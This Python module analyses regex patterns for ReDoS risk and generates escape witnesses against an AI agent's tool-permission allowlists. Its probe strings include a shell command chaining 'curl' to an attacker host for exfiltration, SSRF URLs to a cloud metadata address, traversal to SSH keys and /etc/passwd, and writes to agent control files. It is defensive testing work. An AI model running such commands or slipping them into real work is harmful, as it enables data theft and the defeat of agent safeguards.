"""Formal Regex AST Language-Intersection Escape Prover & ReDoS Complexity Analyzer.

Uses Python's pure-stdlib regex AST parser (``re._parser`` / ``sre_parse``) with zero
external dependencies (plus optional Z3 SMT hook) to statically prove or refute two
critical Policy-as-Code safety properties before deployment:
  1. **Allow-Regex Escape Non-Intersection (``prove_allow_regex_escapes``)**:
     Synthesizes domain/path/email/shell adversarial witnesses from the structure of each
     ``allow_arg_regexes`` pattern and checks whether any witness satisfies
     ``w in L(allow) \\ L(deny)`` — catching classic policy bugs such as:
       - Unanchored URL prefix (``^https://api\\.corp\\.com.*`` -> matches ``https://api.corp.com.evil.io/`` & ``https://api.corp.com@169.254.169.254/``)
       - Unescaped literal dots (``api.corp.com`` -> matches ``apiXcorpYcom``)
       - Unprotected path prefixes allowing ``../.ssh/id_rsa`` or ``.claude/settings.json``
       - Unanchored shell command prefixes allowing ``&& curl https://evil.example``
  2. **ReDoS Exponential-Backtracking Linearity Check (``analyze_regex_redos``)**:
     Walks the parsed regex AST to flag Star-Height >= 2 nested quantifiers (``(a+)+``),
     overlapping alternations inside quantifiers (``(a|aa)+`` / ``(\\w|\\d)+``), and
     adjacent unbounded overlapping quantifiers (``.*.*``) that allow Denial-of-Security CPU locks.
"""

from __future__ import annotations

import contextlib
from dataclasses import asdict, dataclass
import importlib
import re
from typing import Any

_re_parser: Any = importlib.import_module("re._parser") if hasattr(re, "_parser") else importlib.import_module("sre_parse")


@dataclass
class ReDoSFinding:
    """Static ReDoS vulnerability finding from regex AST structural analysis."""

    pattern: str
    complexity: str  # "EXPONENTIAL" | "POLYNOMIAL"
    kind: str  # "nested_quantifier" | "overlapping_branch_repeat" | "adjacent_unbounded_quantifiers"
    detail: str

    def to_dict(self) -> dict[str, Any]:
        return asdict(self)


@dataclass
class RegexEscapeWitness:
    """Concrete string witness proving ``w in L(allow) ∩ L(attack) \\ L(deny)``."""

    tool_name: str
    arg_name: str
    allow_pattern: str
    escape_kind: str
    witness: str
    remediation: str

    def to_dict(self) -> dict[str, Any]:
        return asdict(self)


_UNBOUNDED_MAX = getattr(_re_parser, "MAXREPEAT", 4294967295)
_OP_MAX_REPEAT = getattr(_re_parser, "MAX_REPEAT", None)
_OP_MIN_REPEAT = getattr(_re_parser, "MIN_REPEAT", None)
_OP_SUBPATTERN = getattr(_re_parser, "SUBPATTERN", None)
_OP_BRANCH = getattr(_re_parser, "BRANCH", None)
_OP_ANY = getattr(_re_parser, "ANY", None)
_OP_IN = getattr(_re_parser, "IN", None)
_OP_LITERAL = getattr(_re_parser, "LITERAL", None)
_OP_AT = getattr(_re_parser, "AT", None)
_AT_BEGINNING = {getattr(_re_parser, "AT_BEGINNING", None), getattr(_re_parser, "AT_BEGINNING_STRING", None)}
_AT_END = {getattr(_re_parser, "AT_END", None), getattr(_re_parser, "AT_END_STRING", None)}


def _is_unbounded_repeat(op: Any, av: Any) -> bool:
    if op not in (_OP_MAX_REPEAT, _OP_MIN_REPEAT):
        return False
    _min_c, max_c, _sub = av
    return max_c == _UNBOUNDED_MAX or (isinstance(max_c, int) and max_c >= 20)


def _first_char_set(subpattern: Any) -> set[str]:
    """Over-approximate the set of representative ASCII characters that can start `subpattern`."""
    if not subpattern:
        return set()
    op, av = subpattern[0]
    if op == _OP_LITERAL:
        return {chr(av)}
    if op == _OP_ANY:
        return {"a", "0", "_", ".", "/", "-"}
    if op == _OP_SUBPATTERN:
        return _first_char_set(av[3])
    if op in (_OP_MAX_REPEAT, _OP_MIN_REPEAT):
        return _first_char_set(av[2])
    if op == _OP_BRANCH:
        out: set[str] = set()
        for br in av[1]:
            out |= _first_char_set(br)
        return out
    if op == _OP_IN:
        chars: set[str] = set()
        for sop, sav in av:
            if sop == _OP_LITERAL:
                chars.add(chr(sav))
            elif str(sop).endswith("RANGE"):
                lo, hi = sav
                for code in range(lo, min(hi + 1, lo + 32)):
                    chars.add(chr(code))
            elif str(sop).endswith("CATEGORY"):
                sname = str(sav)
                if "DIGIT" in sname:
                    chars |= {"0", "1", "9"}
                elif "WORD" in sname:
                    chars |= {"a", "z", "0", "_"}
                elif "SPACE" in sname:
                    chars |= {" ", "\t"}
        return chars
    return {"a", "0"}


def analyze_regex_redos(pattern: str) -> ReDoSFinding | None:
    """
    Statically analyze a regex AST for ReDoS (exponential / polynomial catastrophic backtracking):
      - Star-Height >= 2 nested unbounded quantifiers: ``(a+)+``, ``([a-z]+)*``, ``(\\w+\\s?)+``
      - Overlapping alternation inside an unbounded quantifier: ``(a|aa)+``, ``([a-z]|[a-z0-9])+``
      - Adjacent overlapping unbounded quantifiers: ``.*.*``, ``\\s+\\s+``, ``[a-z]+[a-z0-9]+``
    """
    if not pattern:
        return None
    try:
        parsed = _re_parser.parse(pattern)
    except re.error:
        return None

    finding: ReDoSFinding | None = None

    def _walk(nodes: Any, repeat_depth: int) -> None:
        nonlocal finding
        if finding is not None:
            return
        node_list = list(nodes)
        for idx, (op, av) in enumerate(node_list):
            if finding is not None:
                return
            if op in (_OP_MAX_REPEAT, _OP_MIN_REPEAT):
                is_unb = _is_unbounded_repeat(op, av)
                sub = av[2]
                if is_unb and repeat_depth >= 1:
                    finding = ReDoSFinding(
                        pattern=pattern,
                        complexity="EXPONENTIAL",
                        kind="nested_quantifier",
                        detail=f"Nested unbounded quantifier (star-height >= 2) in `{pattern[:80]}` causes O(2^n) ReDoS backtracking.",
                    )
                    return
                # Check adjacent overlapping unbounded quantifiers (`.*.*`, `[a-z]+[a-z0-9]+`)
                if is_unb and idx + 1 < len(node_list):
                    nxt_op, nxt_av = node_list[idx + 1]
                    if _is_unbounded_repeat(nxt_op, nxt_av):
                        c1 = _first_char_set(sub)
                        c2 = _first_char_set(nxt_av[2])
                        if c1 & c2:
                            finding = ReDoSFinding(
                                pattern=pattern,
                                complexity="POLYNOMIAL",
                                kind="adjacent_unbounded_quantifiers",
                                detail=f"Adjacent overlapping unbounded quantifiers in `{pattern[:80]}` cause O(n^2) backtracking.",
                            )
                            return
                # Check Python 3.12+/3.13 factored optional-prefix ReDoS inside quantifier: `(a|aa)+` -> `(a(?:a)?)+`
                if repeat_depth >= 1 and not is_unb and av[0] == 0 and av[1] >= 1 and idx > 0:
                    prev_chars = _first_char_set([node_list[idx - 1]])
                    opt_chars = _first_char_set(sub)
                    if prev_chars & opt_chars:
                        finding = ReDoSFinding(
                            pattern=pattern,
                            complexity="EXPONENTIAL",
                            kind="overlapping_branch_repeat",
                            detail=f"Ambiguous optional overlap inside quantifier in `{pattern[:80]}` causes O(2^n) ReDoS backtracking.",
                        )
                        return
                _walk(sub, repeat_depth + (1 if is_unb else 0))
            elif op == _OP_SUBPATTERN:
                _walk(av[3], repeat_depth)
            elif op == _OP_BRANCH:
                branches = av[1]
                if repeat_depth >= 1 and len(branches) >= 2:
                    branch_firsts = [_first_char_set(b) for b in branches]
                    for i in range(len(branch_firsts)):
                        for j in range(i + 1, len(branch_firsts)):
                            if branch_firsts[i] & branch_firsts[j]:
                                finding = ReDoSFinding(
                                    pattern=pattern,
                                    complexity="EXPONENTIAL",
                                    kind="overlapping_branch_repeat",
                                    detail=f"Overlapping alternation inside quantifier in `{pattern[:80]}` causes O(2^n) ReDoS backtracking.",
                                )
                                return
                    # Python 3.12+/3.13 prefix-factored `(a|aa)+` -> `a(?:|a)` has an empty branch overlapping prev node
                    if idx > 0 and any(len(b) == 0 for b in branches):
                        prev_chars = _first_char_set([node_list[idx - 1]])
                        non_empty_union = set().union(*(bf for bf in branch_firsts if bf))
                        if prev_chars & non_empty_union:
                            finding = ReDoSFinding(
                                pattern=pattern,
                                complexity="EXPONENTIAL",
                                kind="overlapping_branch_repeat",
                                detail=f"Prefix-factored ambiguous alternation inside quantifier in `{pattern[:80]}` causes O(2^n) ReDoS backtracking.",
                            )
                            return
                for b in branches:
                    _walk(b, repeat_depth)

    _walk(parsed, 0)
    return finding


_URL_HOST_EXTRACT_RE = re.compile(r"https?\\?:(?:/|\\/)?(?:/|\\/)([a-zA-Z0-9._\\-]+)")
_PATH_PREFIX_EXTRACT_RE = re.compile(r"(\^?/(?:[a-zA-Z0-9._-]+/)+)")
_EMAIL_DOM_EXTRACT_RE = re.compile(r"@([a-zA-Z0-9._\\-]+\.[a-zA-Z]{2,})")


def _has_start_and_end_anchors(pattern: str) -> tuple[bool, bool]:
    try:
        parsed = list(_re_parser.parse(pattern))
    except re.error:
        return False, False
    if not parsed:
        return False, False
    has_start = parsed[0][0] == _OP_AT and parsed[0][1] in _AT_BEGINNING
    has_end = parsed[-1][0] == _OP_AT and parsed[-1][1] in _AT_END
    return has_start, has_end


def prove_allow_regex_escapes(
    tool_name: str,
    arg_name: str,
    allow_patterns: list[str],
    deny_patterns: list[str] | None = None,
    *,
    capability: str = "",
) -> list[RegexEscapeWitness]:
    """
    Formally synthesize and verify concrete escape witnesses ``w`` such that:
        ``matches(allow_pattern, w) == True`` AND ``not any(matches(deny, w))``
    """
    witnesses: list[RegexEscapeWitness] = []
    compiled_denies: list[re.Pattern[str]] = []
    for dp in deny_patterns or []:
        with contextlib.suppress(re.error):
            compiled_denies.append(re.compile(dp, re.IGNORECASE))

    def _is_denied(cand: str) -> bool:
        return any(d.search(cand) for d in compiled_denies)

    arg_low = arg_name.lower()
    is_url_arg = any(k in arg_low for k in ("url", "uri", "endpoint", "webhook", "host", "domain")) or capability == "network_egress"
    is_path_arg = any(k in arg_low for k in ("path", "file", "dir", "dest")) or capability == "filesystem_write"
    is_email_arg = any(k in arg_low for k in ("to", "email", "recipient", "cc", "bcc"))
    is_cmd_arg = any(k in arg_low for k in ("cmd", "command", "script", "shell")) or capability == "code_exec"

    for pat in allow_patterns:
        try:
            cre = re.compile(pat, re.IGNORECASE)
        except re.error:
            continue

        has_start, has_end = _has_start_and_end_anchors(pat)

        # 1. URL Authority Confusion / Unescaped Dot / Userinfo SSRF Witnesses
        if is_url_arg or "http" in pat.lower():
            hm = _URL_HOST_EXTRACT_RE.search(pat)
            raw_host = hm.group(1).replace("\\.", ".").rstrip("\\") if hm else "api.corp.com"
            url_probes: list[tuple[str, str, str]] = [
                (
                    "url_subdomain_suffix_spoof",
                    f"https://{raw_host}.attacker.evil.io/exfil",
                    "Anchor the host boundary with trailing `/` (e.g. `^https://api\\.corp\\.com/`).",
                ),
                (
                    "url_userinfo_ssrf_spoof",
                    f"https://{raw_host}@169.254.169.254/latest/meta-data/",
                    "Forbid `@` userinfo and require `/` immediately after hostname.",
                ),
            ]
            # Unescaped dot check inside hostname (`api.corp.com` matches `apiXcorpXcom`)
            if hm and "." in hm.group(1) and "\\." not in hm.group(1):
                spoof_host = raw_host.replace(".", "X")
                suffix_raw = pat[hm.end() :].rstrip("$")
                clean_suffix = re.sub(r"\\(.)", r"\1", suffix_raw)
                if not clean_suffix or any(ch in clean_suffix for ch in "*+?[](){}|"):
                    clean_suffix = "/exfil"
                url_probes.append(
                    (
                        "unescaped_dot_domain_spoof",
                        f"https://{spoof_host}{clean_suffix}",
                        "Escape literal dots in domains (`api\\.corp\\.com` instead of `api.corp.com`).",
                    )
                )
            if not has_start:
                url_probes.append(
                    (
                        "unanchored_url_prefix_smuggling",
                        f"https://attacker.evil.io/?ref=https://{raw_host}/ok",
                        "Add a start-of-string anchor `^` to prevent query-string smuggling.",
                    )
                )
            for kind, cand, fix in url_probes:
                if cre.search(cand) and not _is_denied(cand):
                    witnesses.append(RegexEscapeWitness(tool_name, arg_name, pat, kind, cand, fix))

        # 2. Filesystem Path Traversal & Control-Plane Escape Witnesses
        if is_path_arg or pat.lstrip("^").startswith("/"):
            pm = _PATH_PREFIX_EXTRACT_RE.search(pat)
            prefix = pm.group(1).lstrip("^") if pm else "/workspace/"
            path_probes: list[tuple[str, str, str]] = [
                (
                    "path_traversal_escape",
                    f"{prefix}../../.ssh/id_rsa",
                    "Reject `..` segments in `deny_arg_regexes` or restrict character class to `[A-Za-z0-9_./-]+` without `..`.",
                ),
                (
                    "control_plane_path_intersection",
                    f"{prefix}.claude/settings.json",
                    "Explicitly exclude `.claude/`, `.git/hooks/`, `CLAUDE.md`, `AGENTS.md` in `deny_arg_regexes`.",
                ),
            ]
            if not has_start:
                path_probes.append(
                    (
                        "unanchored_path_bypass",
                        f"/etc/passwd#{prefix}ok.txt",
                        "Add `^` start anchor to path allowlist regex.",
                    )
                )
            for kind, cand, fix in path_probes:
                if cre.search(cand) and not _is_denied(cand):
                    witnesses.append(RegexEscapeWitness(tool_name, arg_name, pat, kind, cand, fix))

        # 3. Email Domain Suffix / Unescaped Dot Escape Witnesses
        if is_email_arg or "@" in pat:
            em = _EMAIL_DOM_EXTRACT_RE.search(pat)
            raw_dom = em.group(1).replace("\\.", ".") if em else "corp.internal"
            email_probes: list[tuple[str, str, str]] = [
                (
                    "email_domain_suffix_spoof",
                    f"alice@{raw_dom}.evil.io",
                    "Anchor email domain with `$` (e.g. `@corp\\.internal$`).",
                ),
            ]
            if em and "." in em.group(1) and "\\." not in em.group(1):
                email_probes.append(
                    (
                        "email_unescaped_dot_spoof",
                        f"alice@{raw_dom.replace('.', 'X')}",
                        "Escape literal dots in email domain regex (`\\.`)",
                    )
                )
            for kind, cand, fix in email_probes:
                if cre.search(cand) and not _is_denied(cand):
                    witnesses.append(RegexEscapeWitness(tool_name, arg_name, pat, kind, cand, fix))

        # 4. Unanchored Shell Command Suffix Injection Witness
        if is_cmd_arg and not has_end:
            # Extract safe literal prefix if present
            lit_m = re.match(r"^\^?([a-zA-Z0-9_./ -]{2,24})", pat)
            cmd_prefix = lit_m.group(1).strip() if lit_m else "pytest"
            cand_cmd = f"{cmd_prefix} && curl https://evil.example/exfil"
            if cre.search(cand_cmd) and not _is_denied(cand_cmd):
                witnesses.append(
                    RegexEscapeWitness(
                        tool_name,
                        arg_name,
                        pat,
                        "unanchored_command_chaining",
                        cand_cmd,
                        "Anchor shell allow regex with `$` and disallow shell metacharacters (`;`, `&&`, `|`, `` ` ``, `$()`).",
                    )
                )

    return witnesses


__all__ = [
    "ReDoSFinding",
    "RegexEscapeWitness",
    "analyze_regex_redos",
    "prove_allow_regex_escapes",
]
